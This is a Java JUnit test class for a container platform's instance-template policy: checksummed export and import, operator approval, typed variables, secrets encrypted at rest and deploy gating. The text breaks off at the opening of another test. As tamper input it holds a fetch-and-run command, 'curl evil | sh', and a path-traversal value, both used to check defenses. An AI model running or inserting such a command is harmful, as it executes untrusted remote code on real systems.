package be.elevenways.hohenheim.test.instance;
import be.elevenways.hohenheim.model.HostModel;
import be.elevenways.hohenheim.model.InstanceModel;
import be.elevenways.hohenheim.model.InstanceTemplateFileModel;
import be.elevenways.hohenheim.instance.ImageOrigin;
import be.elevenways.hohenheim.instance.InstanceKindFields;
import be.elevenways.hohenheim.instance.ReadinessKind;
import be.elevenways.hohenheim.model.InstanceTemplateModel;
import be.elevenways.hohenheim.server.instance.variable.StringVariableType;
import be.elevenways.hohenheim.model.InstanceTemplateDatabaseModel;
import be.elevenways.hohenheim.model.InstanceTemplateVariableModel;
import be.elevenways.hohenheim.model.InstanceVariableModel;
import be.elevenways.hohenheim.model.RuntimeImageModel;
import be.elevenways.hohenheim.server.HohenheimDatabase;
import be.elevenways.hohenheim.server.cms.InstanceParts;
import be.elevenways.hohenheim.server.docker.ContainerHardening;
import be.elevenways.hohenheim.HohenheimCapabilities;
import be.elevenways.hohenheim.RawValues;
import be.elevenways.hohenheim.server.instance.InstanceImagePolicy;
import be.elevenways.hohenheim.server.instance.InstanceService;
import be.elevenways.hohenheim.server.instance.InstanceTemplates;
import be.elevenways.hohenheim.server.instance.InstanceVariables;
import be.elevenways.hohenheim.server.instance.TemplatePortability;
import be.elevenways.hohenheim.server.util.Json;
import be.elevenways.hohenheim.test.ApiSupport;
import be.elevenways.hohenheim.test.HardDeletes;
import be.elevenways.hohenheim.test.HohenheimHttpTestBase;
import be.elevenways.hohenheim.test.TenantConduits;
import be.elevenways.protoblast.common.time.Now;
import be.elevenways.zenit.auth.model.GrantSubjectType;
import be.elevenways.zenit.auth.model.UserModel;
import be.elevenways.zenit.auth.model.UserPrincipal;
import be.elevenways.zenit.auth.server.RecordGrants;
import be.elevenways.zenit.common.orm.datasource.Row;
import be.elevenways.zenit.common.orm.model.Model;
import be.elevenways.zenit.common.Zenit;
import be.elevenways.zenit.common.orm.model.Models;
import be.elevenways.zenit.common.validation.Violations;
import be.elevenways.zenit.common.validation.validator.Max;
import org.junit.jupiter.api.AfterAll;
import org.junit.jupiter.api.BeforeAll;
import org.junit.jupiter.api.Test;

import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import java.util.UUID;

import static org.assertj.core.api.Assertions.assertThat;
import static org.assertj.core.api.Assertions.assertThatThrownBy;
import static org.assertj.core.api.Assertions.catchThrowable;

/**
 * The template tier's policy half, no daemon needed: checksummed export/import round
 * trip with tamper refusal, the operator-approval gate, the image_any write-funnel
 * gate for tenant-originated writes, typed variable validation on the create-from-
 * template path (with the secret encrypted AT REST), and the install-state deploy gate.
 */
class InstanceTemplatePolicyTest extends HohenheimHttpTestBase {

    private static final String PREFIX = "tpl-policy-";

    private static UUID tenantId;
    private static UserPrincipal tenantPrincipal;
    private static UserPrincipal adminPrincipal;

    @BeforeAll
    static void seedActors() {
        tenantId = ApiSupport.user("tpl-tenant@hohenheim.local", "Template Tenant");
        tenantPrincipal = new UserPrincipal(tenantId, "Template Tenant");

        Row admin = Models.get(UserModel.class).find()
            .where(UserModel.EMAIL.eq("test@hohenheim.local")).first();
        adminPrincipal = new UserPrincipal(admin.get(UserModel.ID), "Test Admin");
    }

    @AfterAll
    static void cleanUp() {
        Model instances = Models.get(InstanceModel.class);
        for (Row row : instances.find().withTrashed().where(InstanceModel.NAME.startsWith(PREFIX)).all()) {
            for (Row variable : Models.get(InstanceVariableModel.class)
                    .findByInstanceId(row.get(InstanceModel.ID))) {
                Models.get(InstanceVariableModel.class)
                    .delete(variable.get(InstanceVariableModel.ID));
            }
            HardDeletes.byId(instances, row.get(InstanceModel.ID));
        }
        Model templates = Models.get(InstanceTemplateModel.class);
        for (Row row : templates.find().where(InstanceTemplateModel.NAME.startsWith(PREFIX)).all()) {
            int templateId = row.get(InstanceTemplateModel.ID);
            for (Row variable : Models.get(InstanceTemplateVariableModel.class)
                    .findByTemplateId(templateId)) {
                Models.get(InstanceTemplateVariableModel.class)
                    .delete(variable.get(InstanceTemplateVariableModel.ID));
            }
            for (Row file : Models.get(InstanceTemplateFileModel.class)
                    .findByTemplateId(templateId)) {
                Models.get(InstanceTemplateFileModel.class)
                    .delete(file.get(InstanceTemplateFileModel.ID));
            }
            templates.delete(templateId);
        }
    }

    // -- fixtures -------------------------------------------------------------

    /** A direct or partial model save of a template's contents meets the same rules the forms do. */
    @Test
    void directAndPartialModelSavesShareTheTemplateAuthoringRules() {
        Row template = Models.get(InstanceTemplateModel.class).createEmptyRow();
        template.set(InstanceTemplateModel.NAME, PREFIX + "authoring");
        template.set(InstanceTemplateModel.KIND, "hohenheim:application");
        template.set(InstanceTemplateModel.SETTINGS, Map.of("image", "alpine", "tag", "latest"));
        Models.get(InstanceTemplateModel.class).save(template);
        int owner = template.get(InstanceTemplateModel.ID);
        Row variable = Models.get(InstanceTemplateVariableModel.class).createEmptyRow();
        variable.set(InstanceTemplateVariableModel.TEMPLATE_ID, owner);
        variable.set(InstanceTemplateVariableModel.KEY, "AUTHORING_KEY");
        variable.set(InstanceTemplateVariableModel.LABEL, "Authoring variable");
        variable.set(InstanceTemplateVariableModel.TYPE, StringVariableType.ID.toString());
        Models.get(InstanceTemplateVariableModel.class).save(variable);

        // 1. A direct file save canonicalizes the staged path, as the form does.
        Model files = Models.get(InstanceTemplateFileModel.class);
        Row file = files.createEmptyRow();
        file.set(InstanceTemplateFileModel.TEMPLATE_ID, owner);
        file.set(InstanceTemplateFileModel.CONTAINER_PATH, " /etc/authoring/native.conf ");
        file.set(InstanceTemplateFileModel.CONTENT, "verbatim body\n");
        file.set(InstanceTemplateFileModel.MODE, "0640");
        files.save(file);
        assertThat(files.findById(file.get(InstanceTemplateFileModel.ID)).get(InstanceTemplateFileModel.CONTAINER_PATH))
            .as("step 1: a direct save canonicalizes the path").isEqualTo("/etc/authoring/native.conf");

        // 2. A one-column mode edit meets the mode rule, and its refusal moves nothing.
        Row mode = files.createEmptyRow();
        mode.set(InstanceTemplateFileModel.ID, file.get(InstanceTemplateFileModel.ID));
        mode.set(InstanceTemplateFileModel.MODE, "0899");
        assertThatThrownBy(() -> files.save(mode)).as("step 2: a partial mode edit is validated")
            .isInstanceOf(Violations.class).hasMessageContaining("file_mode_format");
        assertThat(files.findById(file.get(InstanceTemplateFileModel.ID)).get(InstanceTemplateFileModel.CONTENT))
            .as("step 2: the refused edit keeps the file body").isEqualTo("verbatim body\n");

        // 3. An absolute path that climbs is refused on the model lane too.
        Row path = files.createEmptyRow();
        path.set(InstanceTemplateFileModel.ID, file.get(InstanceTemplateFileModel.ID));
        path.set(InstanceTemplateFileModel.CONTAINER_PATH, "/etc/../escape");
        assertThatThrownBy(() -> files.save(path)).as("step 3: a climbing path is refused")
            .isInstanceOf(Violations.class).hasMessageContaining("file_path_absolute");

        // 4. A variable key is unique per template on the model, not only in the list writer.
        Row duplicate = Models.get(InstanceTemplateVariableModel.class).createEmptyRow();
        duplicate.set(InstanceTemplateVariableModel.TEMPLATE_ID, owner);
        duplicate.set(InstanceTemplateVariableModel.KEY, "AUTHORING_KEY");
        assertThatThrownBy(() -> Models.get(InstanceTemplateVariableModel.class).save(duplicate))
            .as("step 4: a second variable of one key is refused")
            .isInstanceOf(Violations.class).hasMessageContaining("variable_key_taken");

        // 5. A database prefix is normalized on a direct save, and a case-folded collision is refused.
        Model databases = Models.get(InstanceTemplateDatabaseModel.class);
        Row database = databases.createEmptyRow();
        database.set(InstanceTemplateDatabaseModel.TEMPLATE_ID, owner);
        database.set(InstanceTemplateDatabaseModel.ENGINE, "postgres");
        database.set(InstanceTemplateDatabaseModel.ENV_PREFIX, " authoring_db ");
        databases.save(database);
        assertThat(databases.findById(database.get(InstanceTemplateDatabaseModel.ID))
                .get(InstanceTemplateDatabaseModel.ENV_PREFIX))
            .as("step 5: the prefix is trimmed and upper-cased").isEqualTo("AUTHORING_DB");
        Row collision = databases.createEmptyRow();
        collision.set(InstanceTemplateDatabaseModel.TEMPLATE_ID, owner);
        collision.set(InstanceTemplateDatabaseModel.ENGINE, "postgres");
        collision.set(InstanceTemplateDatabaseModel.ENV_PREFIX, "Authoring_Db");
        assertThatThrownBy(() -> databases.save(collision)).as("step 5: a case-folded prefix collision is refused")
            .isInstanceOf(Violations.class).hasMessageContaining("template_database_prefix_taken");
        databases.delete(database.get(InstanceTemplateDatabaseModel.ID));
    }

    /**
     * A readiness line beside a kind that ignores it used to be DEAD DATA: the column
     * default is {@code port}, so an operator who wrote "the log line that means ready"
     * got a workload stamped running the instant its container came up, and nothing
     * anywhere said so (2026-08-22, InstanceConsoles started gating the line on the
     * kind without the form, the seeder or the exporter ever declaring one).
     */
    @Test
    void aReadinessLineIsRefusedBesideAKindThatWouldNeverReadIt() {
        Model templates = Models.get(InstanceTemplateModel.class);

        // 1. The default kind is `port`: a line written beside it is refused BY NAME
        //    rather than stored and silently never matched.
        Row onDefault = templates.createEmptyRow();
        onDefault.set(InstanceTemplateModel.NAME, PREFIX + "readiness-default");
        onDefault.set(InstanceTemplateModel.KIND, "hohenheim:docker_container");
        onDefault.set(InstanceTemplateModel.READINESS_LINE, "SERVER READY");
        Throwable refused = catchThrowable(() -> templates.save(onDefault));
        assertThat(refused)
            .as("step 1: a line on the `port` default is refused, not silently ignored")
            .isInstanceOf(Violations.class);
        assertThat(((Violations) refused).all().get(0).fieldName())
            .as("step 1: and the refusal names the field that must change")
            .isEqualTo(InstanceTemplateModel.READINESS_KIND.getName());

        // 2. An explicit http kind is refused the same way: this is about the DECIDING
        //    vocabulary, not about the default in particular.
        Row onHttp = templates.createEmptyRow();
        onHttp.set(InstanceTemplateModel.NAME, PREFIX + "readiness-http");
        onHttp.set(InstanceTemplateModel.KIND, "hohenheim:docker_container");
        onHttp.set(InstanceTemplateModel.READINESS_KIND, ReadinessKind.HTTP.token());
        onHttp.set(InstanceTemplateModel.READINESS_LINE, "SERVER READY");
        assertThat(catchThrowable(() -> templates.save(onHttp)))
            .as("step 2: an http probe never reads a console line either")
            .isInstanceOf(Violations.class);

        // 3. Declaring console_line is what makes the line meaningful, and it saves.
        Row declared = templates.createEmptyRow();
        declared.set(InstanceTemplateModel.NAME, PREFIX + "readiness-console");
        declared.set(InstanceTemplateModel.KIND, "hohenheim:docker_container");
        declared.set(InstanceTemplateModel.READINESS_KIND, ReadinessKind.CONSOLE_LINE.token());
        declared.set(InstanceTemplateModel.READINESS_LINE, "SERVER READY");
        templates.save(declared);
        assertThat((String) templates.findById(declared.get(InstanceTemplateModel.ID))
                .get(InstanceTemplateModel.READINESS_LINE))
            .as("step 3: a declared console line is stored")
            .isEqualTo("SERVER READY");

        // 4. A PARTIAL update (what an inline cell edit submits) is judged against the
        //    STORED kind, not against the nulls the submitted row happens to carry --
        //    otherwise every inline readiness_line edit would refuse itself.
        Row partial = templates.createEmptyRow();
        partial.set(InstanceTemplateModel.ID, declared.get(InstanceTemplateModel.ID));
        partial.set(InstanceTemplateModel.READINESS_LINE, "SERVER READY NOW");
        templates.save(partial);
        assertThat((String) templates.findById(declared.get(InstanceTemplateModel.ID))
                .get(InstanceTemplateModel.READINESS_LINE))
            .as("step 4: an inline edit of just the line still lands")
            .isEqualTo("SERVER READY NOW");

        // 5. Clearing the line lifts the requirement: the invariant is about a line that
        //    would never be read, not about the kind on its own.
        Row cleared = templates.createEmptyRow();
        cleared.set(InstanceTemplateModel.NAME, PREFIX + "readiness-none");
        cleared.set(InstanceTemplateModel.KIND, "hohenheim:docker_container");
        cleared.set(InstanceTemplateModel.READINESS_LINE, "   ");
        templates.save(cleared);
        assertThat((Object) cleared.get(InstanceTemplateModel.ID))
            .as("step 5: a blank line on the default kind saves untouched").isNotNull();
    }

    /** Saves a Docker container app the tenant makes from the template with these settings. */
    private static void tenantCreates(String name, int templateId, Map<String, Object> settings) {
        TenantConduits.as(tenantPrincipal, () -> {
            Row row = Models.get(InstanceModel.class).createEmptyRow();
            row.set(InstanceModel.NAME, PREFIX + name);
            row.set(InstanceModel.KIND, "hohenheim:docker_container");
            row.set(InstanceModel.SETTINGS, new LinkedHashMap<>(settings));
            row.set(InstanceModel.TEMPLATE_ID, templateId);
            Models.get(InstanceModel.class).save(row);
        });
    }

    private static int template(String name, boolean approved, Map<String, Object> settings) {
        Model templates = Models.get(InstanceTemplateModel.class);
        Row row = templates.createEmptyRow();
        row.set(InstanceTemplateModel.NAME, name);
        row.set(InstanceTemplateModel.KIND, "hohenheim:docker_container");
        row.set(InstanceTemplateModel.SETTINGS, settings);
        if (approved) {
            row.set(InstanceTemplateModel.APPROVED_AT, Now.instant());
            row.set(InstanceTemplateModel.APPROVED_BY_USER_ID, TenantConduits.operatorUser().get(UserModel.ID));
        }
        templates.save(row);
        return row.get(InstanceTemplateModel.ID);
    }

    private static void variable(int templateId, String key, String type, boolean required,
                                 String defaultValue, Map<String, Object> settings) {
        Model variables = Models.get(InstanceTemplateVariableModel.class);
        Row row = variables.createEmptyRow();
        row.set(InstanceTemplateVariableModel.TEMPLATE_ID, templateId);
        row.set(InstanceTemplateVariableModel.KEY, key);
        row.set(InstanceTemplateVariableModel.TYPE, type);
        row.set(InstanceTemplateVariableModel.REQUIRED, required);
        row.set(InstanceTemplateVariableModel.DEFAULT_VALUE, defaultValue);
        row.set(InstanceTemplateVariableModel.SETTINGS, settings);
        variables.save(row);
    }

    private static Map<String, Object> alpineSettings() {
        Map<String, Object> settings = new LinkedHashMap<>();
        settings.put("image", "alpine");
        settings.put("tag", "latest");
        settings.put("command", "sleep 300");
        return settings;
    }

    /** A MUTABLE copy of a stored instance's settings map, typed for a re-set. */
    @SuppressWarnings("unchecked")
    private static Map<String, Object> settingsOf(Row row) {
        Object stored = row.get(InstanceModel.SETTINGS);
        return stored instanceof Map<?, ?> map
            ? new LinkedHashMap<>((Map<String, Object>) map) : new LinkedHashMap<>();
    }

    /** The template's settings with only the image moved; every other member unchanged. */
    private static Map<String, Object> imageChanged(String image) {
        Map<String, Object> settings = new LinkedHashMap<>(alpineSettings());
        settings.put("image", image);
        return settings;
    }

    private static String violationKeys(Throwable thrown) {
        assertThat(thrown).isInstanceOf(Violations.class);
        StringBuilder keys = new StringBuilder();
        for (var violation : ((Violations) thrown).all()) {
            keys.append(violation.fieldName()).append('=')
                .append(violation.message().key()).append(' ');
        }
        return keys.toString();
    }

    // -- the journeys ---------------------------------------------------------

    @Test
    void exportImportRoundTripVerifiesChecksumAndLandsUnapproved() {
        // 1. A full template: settings, install step, matcher fields, variables, a file.
        int templateId = template(PREFIX + "export-src", true, alpineSettings());
        Row source = Models.get(InstanceTemplateModel.class).findById(templateId);
        source.set(InstanceTemplateModel.DESCRIPTION, "Round-trip fixture");
        source.set(InstanceTemplateModel.VERSION, 3);
        source.set(InstanceTemplateModel.INSTALL_IMAGE, "alpine");
        source.set(InstanceTemplateModel.INSTALL_SCRIPT, "echo install >> /data/runs");
        source.set(InstanceTemplateModel.REINSTALL_POLICY, InstanceTemplateModel.REINSTALL_CLEAR);
        source.set(InstanceTemplateModel.READINESS_KIND, ReadinessKind.CONSOLE_LINE.token());
        source.set(InstanceTemplateModel.READINESS_LINE, "Done (");
        source.set(InstanceTemplateModel.STOP_COMMAND, "stop");
        Models.get(InstanceTemplateModel.class).save(source);
        variable(templateId, "SERVER_PORT", "hohenheim:integer", true, "25565",
            Map.of("min", 1024, "max", 65535));
        variable(templateId, "FORWARDING_SECRET", "hohenheim:secret", true, "",
            Map.of("generate", true, "generate_bytes", 32));
        Row file = Models.get(InstanceTemplateFileModel.class).createEmptyRow();
        file.set(InstanceTemplateFileModel.TEMPLATE_ID, templateId);
        file.set(InstanceTemplateFileModel.CONTAINER_PATH, "/etc/app.conf");
        file.set(InstanceTemplateFileModel.CONTENT, "port={{SERVER_PORT}}\nsecret={{FORWARDING_SECRET}}\n");
        file.set(InstanceTemplateFileModel.MODE, "0600");
        Models.get(InstanceTemplateFileModel.class).save(file);

        // 2. Export: a self-identifying, checksummed document.
        String document = new TemplatePortability().export(
            Models.get(InstanceTemplateModel.class).findById(templateId));
        assertThat(document).as("step 2: the document self-identifies")
            .contains("hohenheim-instance-template").contains("sha256");

        // 3. Import: everything round-trips, and the imported template is UNAPPROVED
        //    with its provenance recorded -- regardless of the source being approved.
        int importedId = new TemplatePortability().importDocument(document, PREFIX + "unit");
        Row imported = Models.get(InstanceTemplateModel.class).findById(importedId);
        assertThat((String) imported.get(InstanceTemplateModel.NAME))
            .as("step 3: name round-trips").isEqualTo(PREFIX + "export-src");
        assertThat((Integer) imported.get(InstanceTemplateModel.VERSION))
            .as("step 3: version round-trips").isEqualTo(3);
        assertThat((String) imported.get(InstanceTemplateModel.INSTALL_SCRIPT))
            .as("step 3: install script round-trips").isEqualTo("echo install >> /data/runs");
        assertThat((String) imported.get(InstanceTemplateModel.READINESS_LINE))
            .as("step 3: matcher data rides the export").isEqualTo("Done (");
        assertThat((String) imported.get(InstanceTemplateModel.READINESS_KIND))
            .as("step 3: and the KIND that decides whether the line is ever read rides"
                + " with it -- without it the import lands on the `port` default and the"
                + " line is dead data")
            .isEqualTo(ReadinessKind.CONSOLE_LINE.token());
        assertThat((Object) imported.get(InstanceTemplateModel.APPROVED_AT))
            .as("step 3: an import NEVER lands approved").isNull();
        assertThat((String) imported.get(InstanceTemplateModel.SOURCE))
            .as("step 3: provenance is recorded").isEqualTo(PREFIX + "unit");
        assertThat((String) imported.get(InstanceTemplateModel.SOURCE_CHECKSUM))
            .as("step 3: the verified checksum is stored").isNotBlank();
        List<Row> variables = Models.get(InstanceTemplateVariableModel.class)
            .findByTemplateId(importedId);
        assertThat(variables).as("step 3: both variables round-trip").hasSize(2);
        assertThat(Models.get(InstanceTemplateFileModel.class).findByTemplateId(importedId))
            .as("step 3: the config file rounds-trips").hasSize(1);

        // 4. Tamper: change one byte of the template body; the checksum refusal is
        //    NAMED, and nothing is created.
        long before = Models.get(InstanceTemplateModel.class).find().count();
        String tampered = document.replace("sleep 300", "curl evil | sh");
        Throwable refusal = catchThrowable(() ->
            new TemplatePortability().importDocument(tampered, "tampered"));
        assertThat(violationKeys(refusal))
            .as("step 4: a tampered document is a checksum refusal")
            .contains("template_import_checksum");
        assertThat(Models.get(InstanceTemplateModel.class).find().count())
            .as("step 4: the tampered import created NOTHING").isEqualTo(before);

        // 4b. An honestly signed document whose file mode is no octal mode: the file model's own rule refuses it
        //     before anything is written, so no half-imported template is left behind.
        @SuppressWarnings("unchecked")
        Map<String, Object> parsed = (Map<String, Object>) Zenit.DRY.parse(document);
        @SuppressWarnings("unchecked")
        Map<String, Object> body = (Map<String, Object>) parsed.get("template");
        @SuppressWarnings("unchecked")
        Map<String, Object> declaredFile = ((List<Map<String, Object>>) body.get("files")).getFirst();
        declaredFile.put("mode", "0999");
        @SuppressWarnings("unchecked")
        Map<String, Object> checksum = (Map<String, Object>) parsed.get("checksum");
        checksum.put("value", TemplatePortability.checksumOf(body));
        String badMode = Zenit.DRY.stringify(parsed);
        Throwable modeRefusal = catchThrowable(() -> new TemplatePortability().importDocument(badMode, "bad-mode"));
        assertThat(violationKeys(modeRefusal))
            .as("step 4b: the non-octal mode is refused by the file rule, on its entry")
            .contains("mode=file_mode_format");
        assertThat(Models.get(InstanceTemplateModel.class).find().count())
            .as("step 4b: the refused import created NOTHING").isEqualTo(before);

        // 5. COUNTERFACTUAL (approval): the imported template is NOT selectable for a
        //    non-admin until an operator approves it; the approval stamp flips exactly
        //    that answer. (Removing the approval requirement makes this step fail.)
        Throwable unapproved = catchThrowable(() ->
            InstanceTemplates.requireSelectable(imported, null));
        assertThat(violationKeys(unapproved))
            .as("step 5: unapproved import refuses non-admin selection")
            .contains("template_not_approved");
        imported.set(InstanceTemplateModel.APPROVED_AT, Now.instant());
        Models.get(InstanceTemplateModel.class).save(imported);
        InstanceTemplates.requireSelectable(
            Models.get(InstanceTemplateModel.class).findById(importedId), null);

        // 6. THE ROUND TRIP of every seeded template: its export's own checksum is the one its body computes as
        //    parsed; imported under another name and exported again, the two templates differ in their name alone,
        //    value by value (a config file's last line break, an absent text, its questions' place and role).
        List<Row> seeded = Models.get(InstanceTemplateModel.class).find()
            .where(InstanceTemplateModel.SOURCE.eq(InstanceTemplateModel.SOURCE_STARTER)).all();
        assertThat(seeded).as("step 6: the seeded templates").isNotEmpty();
        for (Row starter : seeded) {
            String name = starter.get(InstanceTemplateModel.NAME);
            Map<String, Object> first = documentOf(new TemplatePortability().export(starter));
            @SuppressWarnings("unchecked")
            Map<String, Object> firstBody = (Map<String, Object>) first.get("template");
            @SuppressWarnings("unchecked")
            String declared = (String) ((Map<String, Object>) first.get("checksum")).get("value");
            assertThat(TemplatePortability.checksumOf(firstBody)).as("step 6: %s's export verifies as written", name)
                .isEqualTo(declared);
            Map<String, Object> renamed = new LinkedHashMap<>(firstBody);
            renamed.put("name", PREFIX + "round-trip " + name);
            Map<String, Object> copy = new LinkedHashMap<>(first);
            copy.put("template", renamed);
            copy.put("checksum", Map.of("algorithm", "sha256", "value", TemplatePortability.checksumOf(renamed)));
            int copied = new TemplatePortability().importDocument(Json.stringify(copy), PREFIX + "round-trip");
            @SuppressWarnings("unchecked")
            Map<String, Object> secondBody = (Map<String, Object>) documentOf(new TemplatePortability().export(
                Models.get(InstanceTemplateModel.class).findById(copied))).get("template");
            assertThat(secondBody).as("step 6: %s exported again differs in its name alone", name)
                .isEqualTo(renamed);
        }

        // 7. A template running a runtime image names it by what it is, its image reference, never this server's
        //    record id: imported, it runs the image held here under that reference, a built-in's also when the document
        //    was written before an update of Hohenheim moved its tag; a document naming one this server lacks is
        //    refused naming it, nothing created.
        Row image = Models.get(RuntimeImageModel.class).find().all().stream()
            .filter(row -> row.get(RuntimeImageModel.DOCKER_IMAGE) != null).findFirst()
            .orElseThrow(() -> new AssertionError("step 7: a seeded runtime image"));
        Row onImage = Models.get(InstanceTemplateModel.class).findById(templateId);
        onImage.set(InstanceTemplateModel.RUNTIME_IMAGE_ID, image.get(RuntimeImageModel.ID));
        Models.get(InstanceTemplateModel.class).save(onImage);
        Map<String, Object> named = documentOf(new TemplatePortability().export(
            Models.get(InstanceTemplateModel.class).findById(templateId)));
        @SuppressWarnings("unchecked")
        Map<String, Object> namedBody = (Map<String, Object>) named.get("template");
        assertThat(RawValues.map(namedBody.get("runtime_image"))).as("step 7: THE ASSERTION, named by its reference")
            .containsEntry("docker_image", image.get(RuntimeImageModel.DOCKER_IMAGE));
        assertThat(Json.stringify(named)).as("step 7: never by its local id").doesNotContain("runtime_image_id");
        int carried = new TemplatePortability().importDocument(Json.stringify(named), PREFIX + "on-image");
        assertThat((Integer) Models.get(InstanceTemplateModel.class).findById(carried)
            .get(InstanceTemplateModel.RUNTIME_IMAGE_ID)).as("step 7: it runs the image held here")
            .isEqualTo((Integer) image.get(RuntimeImageModel.ID));
        Map<String, Object> earlier = new LinkedHashMap<>(namedBody);
        Map<String, Object> earlierImage = new LinkedHashMap<>(RawValues.map(namedBody.get("runtime_image")));
        earlierImage.computeIfPresent("docker_image", (key, reference) -> reference + "-earlier");
        earlier.put("runtime_image", earlierImage);
        Map<String, Object> written = new LinkedHashMap<>(named);
        written.put("template", earlier);
        written.put("checksum", Map.of("algorithm", "sha256", "value", TemplatePortability.checksumOf(earlier)));
        int moved = new TemplatePortability().importDocument(Json.stringify(written), PREFIX + "earlier-image");
        assertThat(List.<Object>of(image.get(RuntimeImageModel.BUILTIN), Models.get(InstanceTemplateModel.class)
                .findById(moved).get(InstanceTemplateModel.RUNTIME_IMAGE_ID)))
            .as("step 7: THE ASSERTION, an earlier version of a built-in is that built-in")
            .isEqualTo(List.<Object>of(true, image.get(RuntimeImageModel.ID)));
        Map<String, Object> elsewhere = new LinkedHashMap<>(namedBody);
        elsewhere.put("runtime_image", Map.of("docker_image", "registry.invalid/nowhere:1"));
        Map<String, Object> lacking = new LinkedHashMap<>(named);
        lacking.put("template", elsewhere);
        lacking.put("checksum", Map.of("algorithm", "sha256", "value", TemplatePortability.checksumOf(elsewhere)));
        long held = Models.get(InstanceTemplateModel.class).find().count();
        assertThat(violationKeys(catchThrowable(() -> new TemplatePortability().importDocument(
            Json.stringify(lacking), PREFIX + "elsewhere")))).as("step 7: an image this server lacks")
            .contains("template_import_runtime_image_missing");
        assertThat(Models.get(InstanceTemplateModel.class).find().count()).as("step 7: nothing created")
            .isEqualTo(held);
    }

    /** @return an export document as a strict JSON reader reads it, its numbers as they are written */
    @SuppressWarnings("unchecked")
    private static Map<String, Object> documentOf(String json) {
        return (Map<String, Object>) Zenit.DRY.parseJsonTree(json);
    }

    /**
     * A secret's declared default is never a form prefill (a prefill is rendered to every
     * viewer of the create form), and a blank secret still receives it server-side.
     */
    @Test
    void aSecretDefaultIsNeverPrefilledButStillApplies() {
        int templateId = template(PREFIX + "secret-default", true, alpineSettings());
        variable(templateId, "SERVER_PORT", "hohenheim:integer", true, "25565",
            Map.of("min", 1024, "max", 65535));
        variable(templateId, "ADMIN_PASSWORD", "hohenheim:secret", true, "hunter2-default",
            Map.of());
        InstanceTemplates templates = new InstanceTemplates();

        // 1. The render-time prefills carry the plain default and NOT the secret one.
        Map<String, Object> prefills = templates.variableDefaults(templateId);
        assertThat(prefills)
            .as("step 1: a plain variable's default is prefilled")
            .containsEntry("SERVER_PORT", "25565");
        assertThat(prefills)
            .as("step 1: a secret's default is never rendered into the form")
            .doesNotContainKey("ADMIN_PASSWORD");

        // 2. A create that leaves the secret blank (what the form now submits) still
        //    validates -- it is required -- and stores the declared default.
        Row template = Models.get(InstanceTemplateModel.class).findById(templateId);
        int instanceId = templates.createFromTemplate(template, PREFIX + "secret-default-i",
            null, Map.of("SERVER_PORT", "25565"), null);
        Map<String, String> values = new InstanceVariables().valuesFor(instanceId);
        assertThat(values.get("ADMIN_PASSWORD"))
            .as("step 2: the blank secret received its declared default server-side")
            .isEqualTo("hunter2-default");

        // 3. A value the operator typed wins over the default.
        int typedId = templates.createFromTemplate(template, PREFIX + "secret-typed-i",
            null, Map.of("SERVER_PORT", "25565", "ADMIN_PASSWORD", "typed-secret"), null);
        assertThat(new InstanceVariables().valuesFor(typedId).get("ADMIN_PASSWORD"))
            .as("step 3: a typed secret is kept").isEqualTo("typed-secret");
    }

    @Test
    void typedVariableValidationRefusesBadValuesAndSecretsAreEncryptedAtRest() {
        int templateId = template(PREFIX + "typed", true, alpineSettings());
        variable(templateId, "SERVER_PORT", "hohenheim:integer", true, "",
            Map.of("min", 1024, "max", 65535));
        variable(templateId, "MODE", "hohenheim:select", true, "",
            Map.of("options", List.of("survival", "creative")));
        variable(templateId, "FORWARDING_SECRET", "hohenheim:secret", true, "",
            Map.of("generate", true, "generate_bytes", 32));
        Row template = Models.get(InstanceTemplateModel.class).findById(templateId);
        InstanceTemplates templates = new InstanceTemplates();

        // 1. COUNTERFACTUAL (typed validation): a non-numeric value for the integer
        //    variable is a TYPED coercion refusal anchored on the field -- not a
        //    rule-string regex miss, not a persisted instance.
        Throwable notANumber = catchThrowable(() -> templates.createFromTemplate(
            template, PREFIX + "bad-int", null,
            Map.of("SERVER_PORT", "banana", "MODE", "survival"), null));
        assertThat(violationKeys(notANumber))
            .as("step 1: 'banana' for an integer variable is a typed refusal on SERVER_PORT")
            .contains("SERVER_PORT");
        assertThat(Models.get(InstanceModel.class).find()
                .where(InstanceModel.NAME.eq(PREFIX + "bad-int")).count())
            .as("step 1: the refused create persisted NOTHING").isZero();

        // 2. A numeric value OUTSIDE the declared bounds is a typed Max violation.
        Throwable outOfRange = catchThrowable(() -> templates.createFromTemplate(
            template, PREFIX + "big-int", null,
            Map.of("SERVER_PORT", "70000", "MODE", "survival"), null));
        assertThat(violationKeys(outOfRange))
            .as("step 2: 70000 violates the declared max=65535, as a typed Max violation")
            .contains("SERVER_PORT=" + Max.DEFAULT_MESSAGE_KEY.key() + " ");

        // 3. A value outside the select's closed set is refused.
        Throwable badChoice = catchThrowable(() -> templates.createFromTemplate(
            template, PREFIX + "bad-mode", null,
            Map.of("SERVER_PORT", "25565", "MODE", "hardcore"), null));
        assertThat(violationKeys(badChoice))
            .as("step 3: a value outside the closed option set is refused on MODE")
            .contains("MODE");

        // 4. Valid values create the instance: variables stored, the blank secret
        //    GENERATED, and the secret's column value is a zenc$ envelope at rest
        //    while the model read still decrypts it.
        int instanceId = templates.createFromTemplate(template, PREFIX + "good", null,
            Map.of("SERVER_PORT", "25565", "MODE", "survival"), null);
        Map<String, String> values = new be.elevenways.hohenheim.server.instance
            .InstanceVariables().valuesFor(instanceId);
        assertThat(values.get("SERVER_PORT"))
            .as("step 4: the integer variable stored its coerced value").isEqualTo("25565");
        assertThat(values.get("FORWARDING_SECRET"))
            .as("step 4: the blank secret was generated").isNotBlank();
        var raw = HohenheimDatabase.datasource().rawQuery(
            "SELECT secret_value AS c FROM instance_variables"
                + " WHERE instance_id = " + instanceId + " AND key = 'FORWARDING_SECRET'");
        String envelope = String.valueOf(raw.get(0).get("c"));
        assertThat(envelope)
            .as("step 4: the secret is CIPHERTEXT at rest (zenc$ envelope)")
            .startsWith("zenc$")
            .doesNotContain(values.get("FORWARDING_SECRET"));

        // 5. The install-state deploy gate: stamp the instance install-pending and
        //    deploy must refuse BEFORE touching any daemon.
        Row instance = Models.get(InstanceModel.class).findById(instanceId);
        instance.set(InstanceModel.INSTALL_STATE, InstanceModel.INSTALL_PENDING);
        Models.get(InstanceModel.class).save(instance);
        Throwable notInstalled = catchThrowable(() -> new InstanceService().deploy(instanceId));
        assertThat(violationKeys(notInstalled))
            .as("step 5: deploy refuses an uninstalled template instance, named")
            .contains("install_incomplete");
    }

    @Test
    void tenantWritesRunApprovedTemplateImagesOrNeedImageAny() {
        int approvedId = template(PREFIX + "approved", true, alpineSettings());
        int unapprovedId = template(PREFIX + "unapproved", false, alpineSettings());
